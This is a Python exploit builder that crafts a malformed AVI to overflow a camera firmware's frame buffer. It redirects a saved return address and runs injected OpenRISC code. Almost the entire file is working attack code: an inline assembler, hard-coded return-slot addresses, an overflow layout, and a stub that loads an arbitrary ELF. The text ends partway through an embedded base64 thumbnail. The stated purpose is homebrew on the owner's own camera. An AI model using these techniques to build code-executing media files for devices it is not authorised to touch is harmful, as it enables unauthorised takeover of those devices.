#!/usr/bin/env python3
"""Build the code-launch / image-launch AVI of ../video-codelaunch.md.

    python3 mkcodelaunch.py OUT.avi [NAME.elf] [--marker|--lamp] [--on-play] [--clean-sp] [--no-timer-retry] [--capture]

A single malformed AVI that, opened (or played) in the stock firmware's Play Back page, overruns the
first frame buffer, redirects a saved return address, and runs our own OpenRISC code in RAM.

Two modes, chosen by whether a program is given:

  * no program -- run a small bit of our own code planted at CODE_ADDR.  By default it paints six grey
    bands on the LCD (a synthetic test pattern the stock firmware never draws); --marker only writes
    0xdeadbeef to 0x023a0000 and spins (the minimal proof our code ran); --lamp lights the lamp (PB0)
    through the stock GPIO helpers.  All three mask interrupts (SPR 0x18) and feed the watchdog.

  * with a program (rust-sdk/camera-app/build/camera.elf, or another of ours) -- lay its contents into the overflow so the read
    deposits it across RAM; the stub copies the pieces whose place the clip does not fill or the stock firmware still uses (STAGE), then jumps to its entry.  The stub normalises the SDK clock-init
    preconditions first (see launch_stub).  --clean-sp sets a fresh SP; --no-timer-retry uses the
    single (hardware-dropped) timer write instead of the write-poll retry loop.  --capture first saves
    the registers and the top of the stack at CAPTURE, for tools/apxd.py to read once the image runs.

--on-play puts the oversized chunk on a later frame so it fires when the clip is PLAYED, not when the
Play Back page opens (which only previews frame 0).  Frame 0 is then a real thumbnail (THUMBNAIL_JPEG,
shown as the preview), and valid filler frames surround the chunk so the earlier frame decodes cleanly.

On a card the file must be VIDEO/MOV00001.AVI (MOV and five digits).

RAN ON THE CAMERA (owner, 2026-12-23): --marker froze the Play Back menu without rebooting (RAM code
execution through a single file); --lamp lit the lamp; launching a program booted the full Rust `demo` (menu
+ keys), which also solves the screen; and --on-play fired both on play instead of on page open.  So
the magic numbers (FRAME_BUFFER, CODE_ADDR, RETURN_SLOT, RETURN_SLOT_PLAY) transfer from emu unchanged.
The band-draw (compositor sequence) does NOT transfer -- the draw build rebooted the camera.  See the
write-up before any camera run.
"""
import base64 as _base64
import struct
import sys

# --- RAM layout, as the stock player uses it (confirmed on the camera) --------------------------
FRAME_BUFFER = 0x02151e00   # first video frame buffer (../video-parser.md, finding 1)
PAYLOAD_AT   = 0x02151e08   # where the '00dc' chunk data actually lands (buffer + 8)
RAM_END      = 0x02400000   # DDR end; writes past here are dropped
FRAME_LEN    = RAM_END - FRAME_BUFFER  # 0x2ae200 = 2810368 B = 5489 whole 512-byte sectors; chunk data length we declare
CODE_ADDR = 0x02152000 # where we plant our code (low in the buffer, never a return slot)
# The word the sector read (0x02036500) takes as its return address, once memcpy has reloaded its stack
# pointer from our filler, 8 bytes too low.  The real slots are 8 higher: 0x023ffeb4 and 0x023fff1c.
RETURN_SLOT    = 0x023ffeac # on PAGE OPEN (frame 0 preview); measured
RETURN_SLOT_PLAY = 0x023fff14 # while PLAYING frame ON_PLAY_FRAME (measured; stable for the thumbnail filler)
SP_OFFSET      = 0x20       # RETURN_SLOT minus the filler word memcpy reloads as its stack pointer (0x20 on both paths; measured)
CAPTURE        = 0x023e9000 # the low end of what was the program's stack, which it does not reach. --capture: r0..r31 (r9 holds this address instead), CAPTURE_MAGIC at +0x80, the top 512 bytes of RAM at +0x100
CAPTURE_MAGIC  = 0x5354434b # "STCK"
CAPTURE_LEN    = 0x300
# The stock firmware still uses its stack, at the end of the RAM, while it reads the clip, and its own code and data are below PAYLOAD_AT, which the
# clip does not reach. A piece that goes to one of these (all of a program of ours, from 0x02000000 on) travels at STAGE instead, and the stub, once
# nothing of the stock firmware runs any more, puts it in its place.
STOCK_STACK    = 0x023f0000
STAGE          = 0x02160000
SECTOR         = 512
ON_PLAY_FRAME  = 2          # even frame -> buffer A at FRAME_BUFFER, so the same CODE_ADDR/layout as frame 0


# --- tiny OpenRISC assembler (little-endian words, NO branch delay slots) -----------------------
class Asm:
    def __init__(s):
        s.ins, s.lab = [], {}

    def label(s, n):
        s.lab[n] = len(s.ins) * 4

    def _e(s, f):
        s.ins.append(f)

    def movhi(s, d, i):     s._e(lambda pc: (6 << 26) | (d << 21) | (i & 0xffff))
    def ori(s, d, a, i):    s._e(lambda pc: (0x2a << 26) | (d << 21) | (a << 16) | (i & 0xffff))
    def and_(s, d, a, b):   s._e(lambda pc: (0x38 << 26) | (d << 21) | (a << 16) | (b << 11) | 3)
    def addi(s, d, a, i):   s._e(lambda pc: (0x27 << 26) | (d << 21) | (a << 16) | (i & 0xffff))
    def sw(s, off, a, b):   s._e(lambda pc: (0x35 << 26) | (((off & 0xffff) >> 11 & 0x1f) << 21) | (a << 16) | (b << 11) | (off & 0x7ff))
    def lwz(s, d, a, i):    s._e(lambda pc: (0x21 << 26) | (d << 21) | (a << 16) | (i & 0xffff))
    def sfltu(s, a, b):     s._e(lambda pc: (0x39 << 26) | (4 << 21) | (a << 16) | (b << 11))
    def sfeq(s, a, b):      s._e(lambda pc: (0x39 << 26) | (0 << 21) | (a << 16) | (b << 11))
    def sub(s, d, a, b):    s._e(lambda pc: (0x38 << 26) | (d << 21) | (a << 16) | (b << 11) | 2)
    def bf(s, n):           s._e(lambda pc: (4 << 26) | (((s.lab[n] - pc) >> 2) & ((1 << 26) - 1)))
    def j(s, n):            s._e(lambda pc: (0 << 26) | (((s.lab[n] - pc) >> 2) & ((1 << 26) - 1)))
    def jabs(s, a):         s._e(lambda pc: (0 << 26) | (((a - (CODE_ADDR + pc)) >> 2) & ((1 << 26) - 1)))
    def nop(s):             s._e(lambda pc: 0x15000000)
    def mfspr(s, d, a, k):  s._e(lambda pc: (0x2d << 26) | (d << 21) | (a << 16) | (k & 0xffff))
    def mtspr(s, a, b, k):  s._e(lambda pc: (0x30 << 26) | (((k >> 11) & 0x1f) << 21) | (a << 16) | (b << 11) | (k & 0x7ff))

    def li(s, d, v):        # load a 32-bit constant
        s.movhi(d, (v >> 16) & 0xffff)
        if v & 0xffff:
            s.ori(d, d, v & 0xffff)

    def bytes(s):
        return b''.join(struct.pack('<I', f(i * 4) & 0xffffffff) for i, f in enumerate(s.ins))


def _ints_off(s):
    # status/enable register is 0x18 on this chip (re/interrupts.md, measured), NOT 0x11.
    # Clear bits 1,2 (TEE|IEE = ~6): mask both interrupt vectors so nothing else runs while we spin.
    s.mfspr(3, 0, 0x18); s.li(4, 0xfffffff9); s.and_(3, 3, 4); s.mtspr(0, 3, 0x18)


def _marker(s):
    s.li(1, 0x02300000)                               # clean SP, well inside RAM
    s.li(3, 0x023a0000); s.li(4, 0xdeadbeef); s.sw(0, 3, 4)   # *0x023a0000 = 0xdeadbeef


def _fill(s, dst, end, val):
    s.li(10, dst); s.li(11, end); s.li(12, val)
    s.label(f'f{dst:x}')
    s.sw(0, 10, 12); s.addi(10, 10, 4); s.sfltu(10, 11); s.bf(f'f{dst:x}')


def _spr(s, spr, val):
    s.ori(13, 0, spr); s.li(14, val); s.mtspr(13, 14, 0)


def _call(s, func):
    # Call a stock-firmware routine: set r9 (return address) to the instruction right after the
    # jump, then jump.  OpenRISC here has no delay slot, and the callee returns with l.jr r9.
    ret = CODE_ADDR + (len(s.ins) + 3) * 4        # after movhi, ori, jabs
    s.movhi(9, (ret >> 16) & 0xffff); s.ori(9, 9, ret & 0xffff); s.jabs(func)


def payload(draw=True, lamp=False):
    """The OpenRISC code we run after the redirect.  Returns raw bytes placed at CODE_ADDR."""
    s = Asm()
    _ints_off(s)
    _marker(s)
    if lamp:
        # Visible proof: light the lamp (PB0, active high) through the stock GPIO helpers, with
        # mask 0x01 so only pin 0 is touched -- never the printer pins PB5/PB6 on the same bank.
        s.li(3, 1); s.li(4, 1); s.li(5, 0); s.li(6, 0); _call(s, 0x0203300c)   # configure PB0 output
        s.li(3, 1); s.li(4, 1); s.li(5, 1); _call(s, 0x02033238)               # drive PB0 high
    elif draw:
        # NV21 luma plane 0x02094a00 (240 x 320): six grey bands, 12800 bytes each.
        base = 0x02094a00
        for i, g in enumerate((0xff, 0xd0, 0xa0, 0x70, 0x40, 0x18)):
            _fill(s, base + i * 12800, base + (i + 1) * 12800, (g << 24) | (g << 16) | (g << 8) | g)
        _fill(s, 0x020a7600, 0x020b0c00, 0x80808080)       # chroma plane, neutral grey
        # programme the compositor read-out and fire one composite
        for spr, val in ((0xc810, 0x013f00ef), (0xc828, 0x02094a00), (0xc82c, 0x3c),
                         (0xc830, 0x020a7600), (0xc834, 0x3c), (0xc818, 0x00052081),
                         (0xc804, 7), (0xc808, 1), (0xc80c, 1), (0xa854, 0x000257ff), (0xc800, 1)):
            _spr(s, spr, val)
        s.ori(3, 0, 2); s.ori(4, 0, 0xa800); s.mtspr(4, 3, 0)   # SPR 0xa800 = 2 : start readout
    # Watchdog-safe spin: feed the watchdog every iteration with the stock's own write
    # (SPR 0x880c = 0x00050000|selector; selector 5, the stock default). A bare spin lets the
    # 7 s watchdog reset the camera even after our code takes control (re/interrupts.md, watchdog.c).
    s.label('spin')
    _spr(s, 0x880c, 0x00050005)
    s.j('spin'); s.nop()
    return s.bytes()


def _capture(s):
    # r9 is the only register whose value we know (it brought us here), so it is the one we give up.
    s.li(9, CAPTURE)
    for r in range(32):
        s.sw(4 * r, 9, r)
    s.li(12, CAPTURE_MAGIC); s.sw(0x80, 9, 12)
    s.li(10, RAM_END - 0x200); s.li(11, RAM_END)
    s.label('cap')
    s.lwz(12, 10, 0); s.sw(0x100, 9, 12)
    s.addi(10, 10, 4); s.addi(9, 9, 4); s.sfltu(10, 11); s.bf('cap')


def _put_in_place(s, moves, clear):
    """`moves`: (from, to, bytes), whole words, in the order they are made. Then clears `clear`, (start, end) each. Writes the data cache back and empties it, 4 KB at a time, as the kernel does before it starts a program (kernel_jump): what
    was copied is code."""
    for n, (origin, to, size) in enumerate(moves):
        s.li(10, origin); s.li(11, to); s.li(13, to + size)
        s.label(f'copy{n}')
        s.lwz(12, 10, 0); s.sw(0, 11, 12)
        s.addi(10, 10, 4); s.addi(11, 11, 4); s.sfltu(11, 13); s.bf(f'copy{n}')
    for n, (start, end) in enumerate(clear):
        s.li(11, start); s.li(14, end)
        s.label(f'clear{n}')
        s.sw(0, 11, 0); s.addi(11, 11, 4); s.sfltu(11, 14); s.bf(f'clear{n}')
    if moves:
        s.li(10, 0x02000000); s.li(11, RAM_END); s.li(12, 255)
        s.label('cache')
        for register, value in (0x181c, 12), (0x180c, 10), (0x181c, 12), (0x1814, 10):
            s.mtspr(0, value, register)
        s.addi(10, 10, 4096); s.sfltu(10, 11); s.bf('cache')


def launch_stub(entry, clean_sp=False, mask_ints=True, fix_timer=True, timer_retry=True, capture=False, moves=(), clear=()):
    """OpenRISC stub at CODE_ADDR that normalises the clock preconditions then jumps to the image.

    mask_ints: clear TEE|IEE (SPR 0x18 bits 1,2).  The stock firmware leaves external interrupts on
    and its sources live, but the image's crt0 installs its own vector 0x50 only later in
    apx_runtime_init; a stock interrupt in that window would vector through a stale handler.  The
    image re-enables interrupts itself once ready.

    fix_timer: normalise the hardware timer to what apx_clock_init() demands -- control SPR 0x9800 =
    0x721, period SPR 0x9808 = 0x3fff.  A BootROM launch leaves exactly that; the RUNNING stock
    firmware leaves 0x9800 = 0x3809, which apx_clock_init rejects, so the image bails before main.

    timer_retry: the 0x9800 write is in the 32 kHz domain and is dropped until accepted ~1 ms later,
    so write it in the SDK's loop (up to 768 attempts, each polling readback for ~4 ms via the 0x9804
    counter, feeding the watchdog between).  The single-write form (timer_retry=False) is what
    rebooted the camera.
    """
    s = Asm()
    if capture:
        _capture(s)
    if mask_ints:
        s.mfspr(3, 0, 0x18); s.li(4, 0xfffffff9); s.and_(3, 3, 4); s.mtspr(0, 3, 0x18)
    _spr(s, 0x880c, 0x00050005)                          # feed the watchdog up front (stock reload)
    if fix_timer:
        _spr(s, 0x9808, 0x3fff)                          # timer period: plain write
        if timer_retry:
            s.li(16, 768)        # attempts remaining
            s.li(20, 0x721)      # target timer-control value
            s.li(18, 0x3fff)     # 14-bit counter / period mask
            s.li(23, 131)        # ~4 ms in 0x9804 ticks
            s.label('tw_outer')
            s.li(13, 0x9800); s.mtspr(13, 20, 0)                  # write SPR 0x9800 = 0x721
            s.mfspr(17, 0, 0x9804); s.and_(17, 17, 18)            # start = counter & 0x3fff
            s.label('tw_inner')
            s.mfspr(19, 0, 0x9800); s.sfeq(19, 20); s.bf('tw_done')   # readback == 0x721 -> done
            s.mfspr(19, 0, 0x9804); s.and_(19, 19, 18)            # now = counter & 0x3fff
            s.sub(19, 19, 17); s.and_(19, 19, 18)                 # elapsed = (now-start) & 0x3fff
            s.sfltu(19, 23); s.bf('tw_inner')                     # while elapsed < 131: keep polling
            _spr(s, 0x880c, 0x00050005)                           # 4 ms up: feed watchdog
            s.addi(16, 16, -1)                                    # attempts--
            s.sfltu(0, 16); s.bf('tw_outer')                      # while attempts > 0: retry
            s.label('tw_done')
        else:
            _spr(s, 0x9800, 0x721)                       # single write (dropped on hardware)
    _put_in_place(s, moves, clear)
    s.li(7, 0); s.li(8, 0)                               # not the flash's starter (jt5295's rt.rs, FROM_FLASH)
    if clean_sp:
        s.li(1, 0x022f0000)
    s.jabs(entry)
    s.nop()
    return s.bytes()


# --- AVI container (no Pillow: the later frames never decode, frame 0 fires first) --------------
W, H, FRAMES = 320, 240, 30


def _chunk(tag, body):
    return tag + struct.pack('<I', len(body)) + body + b'\0' * (len(body) & 1)


def _list(tag, body):
    return _chunk(b'LIST', tag + body)


def _stream(video):
    if video:
        h = b'vidsMJPG' + struct.pack('<IHH8I4h', 0, 0, 0, 0, 1, 10, 0, FRAMES, 65536, 0, 0, 0, 0, W, H)
        f = struct.pack('<IiiHH4sIiiII', 40, W, H, 1, 24, b'MJPG', W * H * 3, 0, 0, 0, 0)
    else:
        h = b'auds\0\0\0\0' + struct.pack('<IHH8I4h', 0, 0, 0, 0, 2, 16000, 0, FRAMES * 800, 8192, 0, 2, 0, 0, 0, 0)
        f = struct.pack('<HHIIHH', 1, 1, 8000, 16000, 2, 16)
    return _list(b'strl', _chunk(b'strh', h) + _chunk(b'strf', f))


def avi(frame0):
    """Page-open AVI: frame0 is the oversized first-frame data; the later frames are 1-byte dummies."""
    frames = [frame0] + [b'A' for _ in range(1, FRAMES)]
    snd = bytes(1600)
    head = struct.pack('<14I', 100000, 0, 0, 0x10, FRAMES, 0, 2, 65536, W, H, 0, 0, 0, 0)
    hdr = _list(b'hdrl', _chunk(b'avih', head) + _stream(True) + _stream(False))
    body, idx = b'', b''
    for i in range(FRAMES):
        for tag, data in ((b'00dc', frames[i]), (b'01wb', snd)):
            idx += tag + struct.pack('<III', 0x10, 4 + len(body), len(data))
            body += _chunk(tag, data)
    rest = hdr + _list(b'movi', body) + _chunk(b'idx1', idx)
    return b'RIFF' + struct.pack('<I', len(rest) + 4) + b'AVI ' + rest


def code_frame(draw=True, lamp=False, return_slot=None):
    """The oversized frame: a zero fill with our code planted and two words set.

    The last 512-byte copy overwrites the stack frames of the memcpy doing it and of the sector read
    that called it.  memcpy reloads its stack pointer from one filler word, and the sector read then
    takes its return address from the word SP_OFFSET above that.  So we set exactly two words: the
    stack-pointer word to its own address (a valid pointer, 8 below the real slot), and the word
    SP_OFFSET above it -- RETURN_SLOT -- to CODE_ADDR.  Everything else is zero; our code sits at
    CODE_ADDR, a low address away from the stack.  (A self-addressing fill of every word was the
    earlier form; the trace shows the two words alone suffice.)
    """
    n = FRAME_LEN // 4
    words = [0] * n                                       # zero filler

    def off(addr):
        return (addr - PAYLOAD_AT) // 4

    slot = RETURN_SLOT if return_slot is None else return_slot
    words[off(slot - SP_OFFSET)] = slot - SP_OFFSET       # the word memcpy reloads as its stack pointer: its own address
    words[off(slot)] = CODE_ADDR                          # the word the sector read takes as its return: our code
    code = payload(draw, lamp)
    code += b'\0' * ((-len(code)) % 4)
    for i in range(len(code) // 4):
        words[off(CODE_ADDR) + i] = struct.unpack('<I', code[4 * i:4 * i + 4])[0]
    return b''.join(struct.pack('<I', w & 0xffffffff) for w in words)


def launch_frame(path, clean_sp=False, timer_retry=True, return_slot=None, capture=False):
    """The oversized frame for a program (NAME.elf): zeros, with each of its pieces at its place, the launch stub at CODE_ADDR,
    the stack-pointer word set to its own address, and the return slot bent to the stub.
    Returns (frame_bytes, entry, pieces, stub_len)."""
    from pathlib import Path
    sys.path.insert(0, str(Path(__file__).resolve().parent))
    import program_file

    slot = RETURN_SLOT if return_slot is None else return_slot
    _, _, entry, pieces = program_file.load(path)
    frame, taken = bytearray(FRAME_LEN), []

    def put(address, contents, memory, what):
        end = address + memory
        if address < PAYLOAD_AT or end > RAM_END:
            sys.exit(f'{path}: {what} at {address:#x}..{end:#x} is outside what the clip can fill, {PAYLOAD_AT:#x}..{RAM_END:#x}')
        for start, stop, other in taken:
            if address < stop and start < end:
                sys.exit(f'{path}: {what} at {address:#x}..{end:#x} covers {other}')
        taken.append((address, end, what))
        frame[address - PAYLOAD_AT:address - PAYLOAD_AT + len(contents)] = contents

    placed, moves, clear, stage = [], [], [], STAGE
    stub_end = CODE_ADDR + 1024
    for address, contents, memory in pieces:
        if address < PAYLOAD_AT or address + memory > STOCK_STACK:
            size, end = -(-len(contents) // 4) * 4, address + -(-memory // 4) * 4
            if address % 4:
                sys.exit(f'{path}: the piece at {address:#x} does not start at a whole word: the stub cannot put it in place')
            if size:
                moves.append((stage, address, size))
                placed.append((stage, contents, size, f'the piece for {address:#x}'))
            # What the program wants cleared may lie over the stub, which is still needed: that much stays (a program clears its variables itself too).
            clear += [(a, b) for a, b in ((address + size, min(end, CODE_ADDR)), (max(address + size, stub_end), end)) if a < b]
            stage += size
        else:
            placed.append((address, contents, memory, 'a piece'))
    for _, to, size in moves:
        for low, high, what in (CODE_ADDR, stub_end, 'the stub'), (STAGE, stage, 'what is not yet in its place'):
            if to < high and low < to + size:
                sys.exit(f'{path}: a piece at {to:#x}..{to + size:#x} covers {what}')
    code = launch_stub(entry, clean_sp, timer_retry=timer_retry, capture=capture, moves=moves, clear=clear)
    assert len(code) <= stub_end - CODE_ADDR
    put(CODE_ADDR, code, len(code), 'the stub')
    put(slot - SP_OFFSET, struct.pack('<I', slot - SP_OFFSET), 4, 'the stack-pointer word')   # what memcpy reloads: its own address
    put(slot, struct.pack('<I', CODE_ADDR), 4, 'the return slot')
    if capture:
        taken.append((CAPTURE, CAPTURE + CAPTURE_LEN, 'the capture'))
    for piece in placed:
        put(*piece)
    return bytes(frame), entry, pieces, len(code)


# --- trigger on PLAY instead of on page open --------------------------------------------------
# Opening the Play Back page reads only frame 0 (a preview); playing then streams later frames,
# double-buffered (even frame -> buffer A 0x02151e00, odd -> buffer B 0x021d1e00).  Put the blob on
# an even frame >= 2 so it lands in buffer A with the same layout as the frame-0 build, and make the
# other frames a valid thumbnail JPEG so the preview and the earlier frame decode cleanly.  The
# play-path return slot is sensitive to the filler SIZE (a big, detailed frame 0 shifts it); the
# embedded thumbnail below is small enough to keep RETURN_SLOT_PLAY = 0x023fff14 (verified in emu).
# THUMBNAIL_JPEG is the Play Back preview shown for the clip ("PLAY TO LAUNCH"), 320x240 baseline.
THUMBNAIL_JPEG = _base64.b64decode("".join("""
/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4z
NDL/2wBDAQkJCQwLDBgNDRgyIRwhMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjIyMjL/wAARCADwAUADASIAAhEB
AxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS
0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKz
tLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgEC
BAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpj
ZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6
/9oADAMBAAIRAxEAPwDxaiiiukgKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiii
gAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAoo
ooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAK
KKKACiiigAooooAKKKKACiiigAr2vxX8C/8AW3Xhi6/vN9hum/3jtST/AL5UK3uS1eKV9r1MnYD421XR9R0O+ay1SymtLhcnZKmNwBK7lPRlypwwyDjg
1Rr7K1XR9O1yxay1Syhu7dsnZKudpIK7lPVWwxwwwRng15B4r+Bf+tuvDF1/eb7DdN/vHakn/fKhW9yWoUu4HilFXtV0fUdDvmstUsprS4XJ2SpjcASu
5T0ZcqcMMg44NUaoAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACvteviivt
eokNBRRRUgUtV0fTtcsGstUsobu3bJ2SrnaSCu5T1VsMcMMEZ4NeQeK/gX/rbrwxdf3m+w3Tf7x2pJ/3yoVvclq9sopptAfG2q6PqOh3zWWqWU1pcLk7
JUxuAJXcp6MuVOGGQccGqNfZWq6Pp2uWLWWqWUN3btk7JVztJBXcp6q2GOGGCM8GvIPFfwL/ANbdeGLr+832G6b/AHjtST/vlQre5LVSl3EeKUVe1XR9
R0O+ay1SymtLhcnZKmNwBK7lPRlypwwyDjg1RqgCiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKK
KKACvteviivteokNBRRRUgFFFFABRRRQBS1XR9O1yway1Syhu7dsnZKudpIK7lPVWwxwwwRng15B4r+Bf+tuvDF1/eb7DdN/vHakn/fKhW9yWr2yimm0
B8baro+o6HfNZapZTWlwuTslTG4Aldynoy5U4YZBxwao19laro+na5YtZapZQ3du2TslXO0kFdynqrYY4YYIzwa8g8V/Av8A1t14Yuv7zfYbpv8AeO1J
P++VCt7ktVKXcR4pRV7VdH1HQ75rLVLKa0uFydkqY3AEruU9GXKnDDIOODVGqAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKAC
iiigAooooAKKKKACvteviivteokNBRRRUgFFFFABRRRQAUVHNNFbwSTzyJFDGpd5HYKqqBksSeAAOc15l4r+Nej6T5lrocf9p3a7l83JWBG+YZ3dXwQp
wuFYHhqErgemzTRW8Ek88iRQxqXeR2CqqgZLEngADnNeZeK/jXo+k+Za6HH/AGndruXzclYEb5hnd1fBCnC4VgeGrxfxJ4y13xXOX1W+d4Q+5LZPlhj5
bGFHBIDEbjlscEmsGqUe4je8SeMtd8Vzl9VvneEPuS2T5YY+WxhRwSAxG45bHBJrBooqwCiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKK
ACiiigAooooAKKKKACiiigAr7Xr4or7XqJDQUUUVIBRUc00VvBJPPIkUMal3kdgqqoGSxJ4AA5zXmXiv416PpPmWuhx/2ndruXzclYEb5hnd1fBCnC4V
geGoSuB6bNNFbwSTzyJFDGpd5HYKqqBksSeAAOc15l4r+Nej6T5lrocf9p3a7l83JWBG+YZ3dXwQpwuFYHhq8X8SeMtd8Vzl9VvneEPuS2T5YY+WxhRw
SAxG45bHBJrBqlHuI3vEnjLXfFc5fVb53hD7ktk+WGPlsYUcEgMRuOWxwSawaKKsAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooo
oAKKKKACiiigAooooAKKKKACiiigAr7Xr4or6G8V/GvR9J8210OP+07tdy+bkrAjfMM7ur4IU4XCsDw1TJXA9Nmmit4JJ55EihjUu8jsFVVAyWJPAAHO
a8y8V/GvR9J8y10OP+07tdy+bkrAjfMM7ur4IU4XCsDw1eL+JPGWu+K5y+q3zvCH3JbJ8sMfLYwo4JAYjcctjgk1g0lHuBveJPGWu+K5y+q3zvCH3JbJ
8sMfLYwo4JAYjcctjgk1g0UVYBRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUA
FFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQAUUUUAFFFFABRRRQB6F4V03w7D8OdV8Raxon9pzWt6
sKp9rkh+VgoxlTjgsT0NTaE/gTxZq0Oi/wDCL3GkT3RKQ3cGovNtbBIyrDGDjHQ/1q34P/sn/hTmu/259t+wf2im/wCxbfNziPbjd8vXGfaqGk+IfAHh
i9XVNI07Xr3UYQTAuoPCsasQRuOznv6H+tSBDpHhKxTQ/Ha6jAJr3RdkcEyuyhW3SKzAAgHO0dc1wNel+ErybUfBPxGvblt09xHDLI2MZZmlJP5mvNKa
A6HwPoCeJfF1jp8wzaljLcnJUCJRubJHTIG3PuK1viN4f0jTJtK1Xw7EyaNqVvviUszbXU4YZYk9CvGeua2/h9o5t/A2vaqdQsNOutSX+zrSfUJxCgU4
MmGweSOmB1Wr1x4c874Q3ulHWdI1O70mY31v/Z12JikX8atwCB8zt6HilfUDmtC8O6V4q8BX66fa+V4l0w+e22Rm+1Q85wpJAI6fKByF/vVS+H3heDxH
rMk+pnZounxm4vZCSBtAJC5HIzg9OcA45xWV4W8Q3PhbxFaarbZbymxImcCRDwyn6jp6HB7V6N8T9R0/w9ocWgaBA1vFrTf2ldNjBZGPyqPQZHTsFA7m
m77AeXavPY3Gr3UumWn2SxaQ+RBuZiq9BksSST1PPUntXRaPrfhFLezs77wV9ruvljkuf7Vmj3sTjdtAwPoK4+rFh/yEbX/rqv8A6EKLAemeMj4G8JeJ
Z9H/AOEH+1+UqN5v9rTR7tyhvu89M+tc/wCGPC2m6nZaj4k1qWWx8P2chURwndJK5OViUnrgFQSfUdOSLPxj/wCSk33/AFyh/wDQFqzq+R8BvD/k/cOp
S/aMf3sy7c/8BxS6AVItW+HV3cC1n8MX9jbsdv22K/aSRR/eKMNv1xn6Gsfxn4Vk8J6wtsLhbmyuIxPaXK9JY26e2R/ge9c5Xo/j/K/D/wABpN/x8Czl
bnqEOzb+GMYp7MDA+HWkWGu+O9N03U4PPtJvN3x72XdtiZhypBHKg8GsHU4Ut9VvIIl2xxzuqrknChiAOa6z4R/8lP0f/tt/6JeuW1n/AJDmof8AXzJ/
6EaOoFWKJ7iaOGJC8sjBUVerMTgAV6n418C6Fpvg+WXR0J1XRpIYtUcSMwfeiksASQPmZegH8XpWF8KNJiv/ABkl/dvHHY6VG15NJKwVFK/dyx4GGIbP
opruPCmjmTXdfi1TxR4bvYfEEUkckFnqAkk8xiSpVSoztDNj8PSk2BwXwy0LTfEHiG8tdUtvtEMdhLMi72XDKygHKkHueOlcXXpnwmtJtP8AHurWFwu2
4hsLiF1/2lZQR+hrzOmtwO08ZaDpuleF/CN5ZW3lT6hZtLctvZvMYBMHBJA+8emOtdB8TfA2i6XFLc+G7dof7PZE1C38xnKrIMpKCxJxnKnnrjjqaofE
M48GeAlP3hpzHHsRHitrxvryaD8Yrh7pPN026tY7a+g6h4WUBuPUfeHuPekByHgzRNO1bQfFVzfW3mzWOnma3bey7H+bnAIB6Dg5FJ4S8K2F9pV94i1+
5mt9EsWCMIQPMuJTjCLngdRk+/bkjqtF0B/Dlt4+sS/mwHSfNtphyJoWDFWB75HX3BrL1M/8WF0YQ/d/tV/P2/3sSbc/hj9KLgQWmofDvVbyPT5vDt5p
UUrCNb9L9pWUngMysNoHrjNO0TwPDZ/F2DwtrUYurXdJnazIJV8pmVsqQR0XIB6gjmvP6734Zafe6b8V9Gt760uLWbEreXPGyNgwvg4YA4pvQDjtWgjt
tZvreFdsUVxIiLknChiAMnnoK6fUNC02D4S6Trcdtt1Ge/eGSfex3IA+BtztH3RyBnir+reI/Bces3yTeAfNlW4kVpP7YmXcwY5bAGBk84rS8X3en3vw
Z0WfS9M/s20bU2C232hptpCyZO5uTk80XA8rooopgFFFFABRRRQAUUUUAFFFFABRRRQB1dh4msrX4a6p4ckiuDeXd4k6Oqr5YVduQTuzn5T0B7VylFFA
HaeCPEuiaNo3iDS9cj1BoNVSFA1iqFlC788swAPzDHB70p/4Vfjj/hMM/wDbrXFUUWA6rxR4lsdT0HQNF0qK4itNNgIk85VUyTMcswCseM5Izz8xpvgL
xPb+FfEZu72KWawmge3uYogGZlYZGASAfmC9+ma5eiiwEtz5H2ub7L5n2fe3leYAG25+XcASM4xnk103jrxNZeJrvSpbKK4jW006O1cTqqkspYkrhjxy
OuD7VylFABUttIsN1DKwJVHViB1wDmoqKAOm8feIrTxV4uudWsY547eVEVVmVVYFVCnIUkdR61b8J+KrCz0e98N+IbaW40S9YSboSPNt5RjDrng9Bke3
fJB46iiwHdR6T8O7KYXU3ie+1CBTu+xQ6e0Ujf7Jdjt+uMfhWJ4v8UT+K9aN68K29vEiw21up+WGJei/XuT/AExWBRRYDovA2vWvhnxlYaxepNJb2/mb
